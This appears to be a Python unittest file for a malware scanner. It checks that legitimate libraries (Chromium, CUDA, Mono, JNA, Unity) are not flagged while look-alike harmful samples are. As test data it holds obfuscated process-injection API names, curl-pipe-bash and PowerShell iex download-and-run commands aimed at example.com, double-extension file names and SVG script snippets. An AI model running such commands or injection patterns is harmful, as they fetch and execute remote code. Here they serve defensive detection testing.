# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""False alarms found by rating 79,000 libraries, Python files, pages and archives of an ordinary PC: Git's library for Unix programs,
Chromium's start library, NVIDIA's CUDA, Unity's window library, and texts that only look like something else. Each with the
harmful file that looks like it. All samples are made here and only read."""
import struct
import types
import unittest

from tests import _env  # noqa: F401
import coderules as C
import engine as E
import yararules
from tests.test_deep_programs import version
from tests.test_fp_fixes import pe, scan

P = lambda x: x.replace('~~', '')  # noqa: E731
INJECTS = ['WriteProcess~~Memory', 'CreateRemote~~Thread', 'VirtualAlloc~~Ex', 'OpenProcess']
INJECTS = [P(x) for x in INJECTS]
CAN = 'can write code into other running programs'
UNIX = [b'cygwin_internal', b'cygwin_conv_path', b'cygwin_split_path', b'fork', b'vfork'] + [b'fn%d' % i for i in range(1600)]
ELF = sorted(E._CHROME_ELF)
MONO = [b'mono_jit_init', b'mono_runtime_invoke'] + [b'mono_f%d' % i for i in range(900)]


def points(r, start):
    return [x[0] for x in r['reasons'] if x[1].startswith(start)]


def library(offers, takes='user32.dll', **about):
    """A harmless DLL that offers functions of these names, imports from one library, and says who made it."""
    b = bytearray(pe(INJECTS))
    b = b.replace(b'user32.dll\0', takes.encode().ljust(10, b'\0')[:10] + b'\0')
    names, table = b'', b''
    base = 0x4000 + 40 + 4 * len(offers)
    for n in offers:
        table += struct.pack('<I', base + len(names))
        names += n + b'\0'
    body = struct.pack('<IIIIIIIIII', 0, 0, 0, 0, 1, len(offers), len(offers), 0, 0x4000 + 40, 0) + table + names
    body += bytes(-len(body) % 8)
    ver = len(body)
    if about:
        v = version(**about)
        body += struct.pack('<12xHHII', 0, 1, 16, 0x80000018) + struct.pack('<12xHHII', 0, 1, 1, 0x80000030)
        body += struct.pack('<12xHHII', 0, 1, 0x409, 0x48) + struct.pack('<IIII', 0x4000 + ver + 0x58, len(v), 0, 0) + v
    body += bytes(-len(body) % 0x200)
    i = b.find(b'.edata')
    struct.pack_into('<8sIIII', b, i, b'.edata', len(body), 0x4000, len(body), 0x2600)
    struct.pack_into('<II', b, 0x80 + 24 + 96, 0x4000 if offers else 0, 40)
    if about:
        struct.pack_into('<II', b, 0x80 + 24 + 96 + 16, 0x4000 + ver, len(body) - ver)
    return bytes(b[:0x2600]) + body


class Known(unittest.TestCase):
    def test_known_library(self):
        two = 2 << 20
        self.assertTrue(E.known_library(UNIX, ['kernel32.dll'], two))
        self.assertTrue(E.known_library(MONO + [b'GC_%d' % i for i in range(30)], ['ws2_32.dll'], two))
        self.assertTrue(E.known_library(ELF, ['KERNEL32.dll', 'ntdll.dll'], 9))
        self.assertTrue(E.known_library([b'PyInit_win32process'], ['kernel32.dll', 'pywintypes312.dll'], 9))
        for how, a in {'few functions': (UNIX[:900], [], two), 'a small file': (UNIX, [], 9000), 'without fork': (UNIX[:3] + UNIX[5:], [], two),
                       'reaches the internet': (ELF, ['kernel32.dll', 'ws2_32.dll'], 9), 'half of them': (ELF[:9], ['kernel32.dll'], 9),
                       'python, internet': ([b'PyInit_win32process'], ['pywintypes312.dll', 'wininet.dll'], 9), 'python, alone': ([b'PyInit_win32process'], ['kernel32.dll'], 9),
                       'a small Mono': (MONO, [], 9000), 'Mono with much else': (MONO + UNIX[5:900], [], two), 'Mono without its start': (MONO[2:], [], two),
                       'another module': ([b'PyInit_tool'], ['pywintypes312.dll'], 9), 'nothing': ([], [], two)}.items():
            with self.subTest(how):
                self.assertEqual(E.known_library(*a), '')

    def test_in_a_program(self):
        self.assertEqual(points(scan('chrome_elf.dll', library(ELF, 'ntdll.dll')), CAN), [10])
        self.assertEqual(points(scan('chrome_elf.dll', library(ELF[:5], 'ntdll.dll')), CAN), [20])
        self.assertEqual(points(scan('chrome_elf.dll', library(ELF, 'ws2_32.dll')), CAN), [20])

    def test_chromium_as_a_library(self):
        cef, large = [b'cef_initialize', b'cef_execute_process'] + [b'cef_f%d' % i for i in range(180)], 100 << 20
        self.assertEqual(E.chromium_library(cef, large), 'Chromium')
        self.assertEqual(E.chromium_library([b'?f%d@QWebEnginePage@@' % i for i in range(400)], large), 'Chromium')
        for a in ((cef, 5 << 20), (cef[2:], large), (cef[:100], large), ([], large), (ELF, large)):
            self.assertEqual(E.chromium_library(*a), '')

    def test_javas_bridge(self):
        """Java programs unpack it under a new name at every start."""
        jna = [b'Java_com_sun_jna_Native_f%d' % i for i in range(60)]
        self.assertEqual(points(scan('jna8573124733765.dll', library(jna, OriginalFilename='jnidispatch.dll')), 'was renamed'), [])
        for name, offers in (('jna8573124733765.dll', jna[:9]), ('update.dll', jna), ('jna.dll', jna), ('jna12.dll', [b'run%d' % i for i in range(60)])):
            with self.subTest(name, n=len(offers)):
                self.assertEqual(points(scan(name, library(offers, OriginalFilename='jnidispatch.dll')), 'was renamed'), [5])

    def test_names_with_another_number(self):
        for a, b in (('glfw3.dll', 'glfw.dll'), ('sdl_ttf.dll', 'sdl2_ttf.dll')):
            self.assertTrue(E.other_version(a, b))
        for a, b in (('glfw3.dll', 'glew.dll'), ('a1.dll', 'a2b.dll'), ('tool1.exe', 'tool.exe'), ('1234567.dll', '89.dll')):
            self.assertFalse(E.other_version(a, b), (a, b))


class Makers(unittest.TestCase):
    CUDA = [b'curand_%d' % i for i in range(27)] + [b'NvOptimusEnablement']
    SAYS = {'CompanyName': 'NVIDIA Corporation', 'ProductName': 'NVIDIA CUDA RAND Library'}

    @staticmethod
    def unsigned(data, name):
        r = scan(name, data)
        E.apply_signature(r, 'NotSigned', '', '')
        return sum(points(r, 'claims to be made by') + points(r, 'says it is made by')), sum(points(r, 'is a build of'))

    def test_cuda(self):
        self.assertEqual(self.unsigned(library(self.CUDA, **self.SAYS), 'curand64_10.dll'), (0, 4))
        for how, b in {'other functions': library([b'run%d' % i for i in range(30)], **self.SAYS), 'too few': library(self.CUDA[:9], **self.SAYS), 'none': library([], **self.SAYS),
                       'another product': library(self.CUDA, CompanyName='NVIDIA Corporation', ProductName='NVIDIA Driver'),
                       'reaches the internet': library(self.CUDA, 'ws2_32.dll', **self.SAYS)}.items():
            with self.subTest(how):
                claim, build = self.unsigned(b, 'curand64_10.dll')
                self.assertGreaterEqual(claim, 10)
                self.assertEqual(build, 0)

    def test_cuda_with_functions_in_a_namespace(self):
        """cublasLt64_12.dll, which comes with PyTorch, was Suspicious (38)."""
        says = {'CompanyName': 'NVIDIA Corporation', 'ProductName': 'NVIDIA CUDA BLAS Library'}
        offers = [b'?Initialize%d@cask_cublas@@YA?AW4Status@1@@Z' % i for i in range(60)] + [b'cublasLtMatmul', b'cublasLtCreate']
        self.assertEqual(self.unsigned(library(offers, **says), 'cublasLt64_12.dll'), (0, 4))
        for b in (library([x.replace(b'cask_cublas', b'tools') for x in offers], **says), library(offers, 'ws2_32.dll', **says)):
            claim, build = self.unsigned(b, 'cublasLt64_12.dll')
            self.assertGreaterEqual(claim, 10)
            self.assertEqual(build, 0)

    def test_a_tool_of_cuda(self):
        """ptxas.exe, which comes with AI packages for Python, was Suspicious (30)."""
        inside = b'MZ' + b'\0'.join((b'.nv.info', b'.nv.constant0', b'.nv.shared', b'.nv.global', b'.nv.callgraph', b'EIATTR_REGCOUNT'))
        self.assertTrue(E.cuda_tool(inside, 'ptxas.exe', 'PTXAS.EXE', [b'KERNEL32.dll']))
        for how, x in {'renamed': (inside, 'svchost.exe', 'PTXAS.EXE', ['kernel32.dll']), 'only the name': (b'MZ .nv.info', 'ptxas.exe', 'PTXAS.EXE', ['kernel32.dll']),
                       'another program': (inside, 'setup.exe', 'setup.exe', ['kernel32.dll']), 'reaches the internet': (inside, 'ptxas.exe', 'PTXAS.EXE', ['kernel32.dll', 'ws2_32.dll'])}.items():
            self.assertFalse(E.cuda_tool(*x), how)

    def test_firebase_in_a_unity_game(self):
        def rate(**more):
            r = E.new_result('C:\\Users\\example\\Game\\Firebase.App.dll')
            r.update({'kind': 'pe', 'company': 'Google Inc.', 'original_name': 'Firebase.App.dll', 'looks': 0.0002, 'downloaded': True})
            r['details'].update({'product': 'Firebase', 'program': '32-bit DLL (.NET)'})
            r['details'].update(more.pop('details', {}))
            r.update(more)
            E.apply_signature(r, 'NotSigned', '', '')
            return sum(p for p, t, h in r['reasons'])
        self.assertLess(rate(), 20)
        for more in ({'looks': 0.3}, {'original_name': 'a.dll'}, {'details': {'program': '64-bit program'}}, {'details': {'product': 'Chrome'}}, {'company': 'Google LLC'}):
            self.assertGreaterEqual(rate(**more), 40, more)

    def test_monos_library_for_encryption(self):
        dpapi, keys = (12, 'can decrypt passwords Windows has saved (DPAPI)', False), (10, 'can record keystrokes', False)
        maker, name = 'Mono development team', 'System.Security.dll'
        self.assertEqual([x[0] for x in E.mono_security([(5, 'not digitally signed', False), dpapi], maker, name, name)], [5, 2])
        for x in (([dpapi, keys], maker, name, name), ([dpapi], 'Somebody', name, name), ([dpapi], maker, name, 'a.dll'), ([dpapi], maker, 'a.dll', 'a.dll'), ([keys], maker, name, name)):
            self.assertEqual(E.mono_security(*x), x[0])

    def test_a_certificate_of_its_own(self):
        def rate(**more):
            r = E.new_result('UnityPlayer.dll')
            r.update({'kind': 'pe', **more})
            E.apply_signature(r, 'NotTrusted', 'Some Studio', '')
            return sum(p for p, t, h in r['reasons'])
        self.assertEqual(rate(looks=0.0001), 8)
        for more in ({}, {'looks': 0.02}, {'looks': 0.0001, 'downloaded': True}):
            self.assertEqual(rate(**more), 15, more)

    def test_open_image_denoise(self):
        offers, says = [b'?f%d@oidn@@' % i for i in range(9)], {'CompanyName': 'Intel', 'ProductName': 'Intel(R) Open Image Denoise'}
        self.assertEqual(self.unsigned(library(offers, **says), 'OpenImageDenoise_core.dll'), (0, 4))
        for b in (library([b'run', b'go'], **says), library([], **says), library(offers, CompanyName='Intel', ProductName='Intel Driver'), library(offers, 'ws2_32.dll', **says)):
            self.assertGreaterEqual(self.unsigned(b, 'OpenImageDenoise_core.dll')[0], 10)

    def test_what_windows_keeps_of_net_programs(self):
        def rate(path):
            r = E.new_result(path)
            r.update({'kind': 'pe', 'company': 'Microsoft Corporation', 'looks': 1, 'reasons': [(20, 'contains commands to switch off or blind antivirus (a)', False), (40, 'contains commands (hard)', True)]})
            E.apply_signature(r, 'NotSigned', '', '')
            return [p for p, t, h in r['reasons']]
        kept = 'C:\\Windows\\assembly\\NativeImages_v4.0.30319_64\\A\\8ff0\\'
        self.assertEqual(rate(kept + 'A.ni.dll'), [6, 40, 5, 10])
        self.assertEqual(rate('C:\\Windows\\Microsoft.NET\\assembly\\GAC_32\\A\\A.dll'), [20, 40, 5, 10])
        for path in (kept + 'A.dll', 'C:\\Users\\Public\\Windows\\assembly\\NativeImages_v4\\A.ni.dll', 'C:\\Windows\\Temp\\A.ni.dll'):
            with self.subTest(path):
                self.assertEqual(rate(path)[0], 20)

    def test_what_visual_studio_fills_in(self):
        def rate(**more):
            r = E.new_result('UnityEngine.UI.dll')
            r.update({'kind': 'pe', 'company': 'Microsoft', 'filled_in': True, **more})
            E.apply_signature(r, 'NotSigned', '', '')
            return sum(p for p, t, h in r['reasons'])
        self.assertEqual(rate(), 8)
        self.assertGreaterEqual(rate(filled_in=False), 15)

    def test_when_it_is_filled_in(self):
        """Only for a .NET library, only this word, and only when nothing else in it speaks of Microsoft."""
        r = scan('a.dll', library([b'a'], CompanyName='Microsoft', ProductName='guisystem'))
        self.assertFalse(r['filled_in'])                                # (no .NET library)


class SmallCommands(unittest.TestCase):
    """LibreHardwareMonitor asks the processor for its clock with a command of ten bytes that it puts into memory (.NET)."""
    HEAD = [P('virtual~~alloc("0", "%unknown", "12288", "64")')]
    TAIL = [P('getdelegate~~forfunctionpointer("%unknown")'), P('from~~base64string()')]

    def signs(self, *copies):
        text = [*self.HEAD, *(P('marshal.co~~py(') + x + ')' for x in copies), *self.TAIL]
        return [w for p, w in C.net_signs(types.SimpleNamespace(commands=text, shown=[], said=lambda: []))]

    def test_a_few_bytes_that_stand_in_it(self):
        self.assertEqual(self.signs('"\x0f1abc", "0", "%unknown", "10"', '"abc\x0f\xa2de", "0", "%unknown", "31"'), [])

    def test_only_reading(self):
        self.assertEqual(self.signs('"%unknown", "%unknown", "0", "%unknown"'), [])

    def test_a_block_that_is_not_known(self):
        for x in ('"%unknown", "0", "%unknown", "%unknown"', '"%unknown", "%unknown", "%unknown", "%unknown"', '"' + 'a' * 300 + '", "0", "%unknown", "300"', '"%unknown", "0", "%unknown", "10"'):
            with self.subTest(x[:40]):
                self.assertTrue(self.signs(x))
                self.assertTrue(self.signs('"abc", "0", "%unknown", "3"', x))


class Texts(unittest.TestCase):
    def rule(self, text):
        return [x['rule'] for x in yararules.scan(b'MZ' + bytes(200) + text.encode() + bytes(20), 'a.exe', {}) if x['rule'].startswith('Double_Ext')]

    def test_a_name_that_goes_on(self):
        for text in ('n==r.doc.scr' + 'ollTop', 'a.doc.scr' + 'ollLeft=1', 'x.pdf.exe' + 'cute()'):
            with self.subTest(text):
                self.assertEqual(self.rule(text), [])
        for text in ('invoice.pdf.exe', 'photo.JPG.scr" ', 'letter.docx.exe\r\n', 'a.doc.scr'):
            with self.subTest(text):
                self.assertTrue(self.rule(text))

    def test_the_word_of_a_tar_file(self):
        head = bytearray(b'// reads archives\n'.ljust(512, b' '))
        head[257:262] = b'ustar'
        for after, tar in ((b'\0', True), (b' ', True), (b'\\', False), (b"'", False)):
            head[262:263] = after
            with self.subTest(after):
                self.assertEqual(E.tar_header(bytes(head)), tar)

    def test_a_picture_with_nothing_in_its_script(self):
        def svg(x):
            r = E.new_result('a.svg')
            E.analyze_blob(r, 'a.svg', ('<svg xmlns="http://www.w3.org/2000/svg">' + x + '</svg>').encode(), E.new_ctx(), 0)
            return points(r, 'picture (.svg) that contains')
        for x in ('<script xmlns="" />', '<script></script>', '<script type="text/javascript">\n</script>'):
            with self.subTest(x):
                self.assertEqual(svg(x), [])
        for x in ('<script>a()</script>', '<script href="https://example.com/a.js"/>', '<script src="a.js"></script>', '<script/><script>a()</script>',
                  '<script xlink:href="data:,a()" />', '<g onload="a()"/><script/>'):
            with self.subTest(x):
                self.assertEqual(svg(x), [20])

    def test_a_makers_command_in_python(self):
        def rate(address, more=''):
            text = '"""Install: `' + P('cu~~rl -LsSf ') + address + P(' | ba~~sh -s') + more + '`."""\nprint(1)\n'
            r = E.new_result('skills.py')
            E.analyze_blob(r, 'skills.py', text.encode(), E.new_ctx(), 0)
            return sum(p for p, t, h in r['reasons'])
        self.assertLess(rate('https://hf.co/cli/install.sh'), 10)
        for address, more in (('https://hf.co.example.com/cli/install.sh', ''), ('https://example.com/install.sh', ''), ('https://hf.co/someone/files/install.sh', ''),
                              ('https://hf.co/cli/install.sh', ' -- a b')):
            with self.subTest(address, more=more):
                self.assertGreaterEqual(rate(address, more), 20)

    def test_a_makers_command_with_options(self):
        """huggingface_hub's _cli_utils.py was Suspicious (35)."""
        def rate(address, call='iwr -useb ', before='', after=')))'):
            text = 'import subprocess\nx = "' + before + P('& ([scriptblock]::Create((') + P(call) + address + after + ' -Quiet"\nsubprocess.run(["power' + 'shell", "-Command", x])\n'
            r = E.new_result('tool.py')
            E.analyze_blob(r, 'tool.py', text.encode(), E.new_ctx(), 0)
            return sum(p for p, t, h in r['reasons'])
        self.assertLess(rate('https://hf.co/cli/install.ps1'), 10)
        self.assertLess(rate("'https://dot.net/v1/dotnet-install.ps1'", 'Invoke-WebRequest -UseBasicParsing '), 10)
        for x in (('https://hf.co.example.com/cli/install.ps1',), ('https://example.com/install.ps1',), ('https://hf.co/cli/../someone/install.ps1',), ('http://hf.co/cli/install.ps1',),
                  ('https://hf.co/cli/install.ps1', 'iwr -useb ', P('iex (irm https://example.com/a.ps1); ')),
                  ('https://hf.co/cli/install.ps1', 'iwr -useb ', '', P(' https://example.com/a.ps1)))'))):
            with self.subTest(x[0]):
                self.assertGreaterEqual(rate(*x), 20)

    def test_a_command_that_is_only_spoken_of(self):
        def rate(address):
            r = E.new_result('tool.py')
            E.analyze_blob(r, 'tool.py', ('# see https://example.com\n# `' + P('iwr ') + address + P(' | iex') + '` cannot take parameters\nprint(1)\n').encode(), E.new_ctx(), 0)
            return sum(p for p, t, h in r['reasons'])
        self.assertLess(rate('...'), 10)
        self.assertLess(rate('<url>'), 10)
        self.assertGreaterEqual(rate('https://example.com/a.ps1'), 20)


if __name__ == '__main__':
    unittest.main()
